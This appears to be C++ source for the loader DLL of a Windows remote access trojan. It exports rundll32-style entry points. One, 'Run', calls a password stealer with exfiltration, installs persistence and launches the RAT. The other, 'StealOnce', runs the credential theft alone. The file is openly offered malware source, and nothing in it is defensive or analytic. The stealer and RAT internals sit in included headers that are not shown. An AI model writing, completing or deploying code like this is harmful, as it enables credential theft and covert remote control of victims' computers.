#include <windows.h>
#include <gdiplus.h>
#include "modules/rat.h"
#include "modules/stealpass.h"

#pragma comment(lib, "gdiplus.lib")

static HMODULE gHmod = nullptr;
static HANDLE gWorker = nullptr;

static DWORD WINAPI DllWorker(LPVOID) {
    SetRatDllMode(gHmod);
    bool first = ClaimRatInstance();

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = RunStealPassAndExfil();

    if (!first) {
        if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
        return 0;
    }
    InstallRatDllPersistence();
    RunRat(sys.user, sys.host);
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}

extern "C" __declspec(dllexport) void CALLBACK Run(HWND, HINSTANCE, LPSTR, int) {
    if (!gWorker)
        gWorker = CreateThread(nullptr, 0, DllWorker, nullptr, 0, nullptr);
    if (gWorker)
        WaitForSingleObject(gWorker, INFINITE);
}


extern "C" __declspec(dllexport) void CALLBACK StealOnce(HWND, HINSTANCE, LPSTR, int) {
    SetRatDllMode(gHmod);
    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);
    RunStealPassAndExfil();
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
}

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        gHmod = (HMODULE)h;
        DisableThreadLibraryCalls((HMODULE)h);
    }
    return TRUE;
}
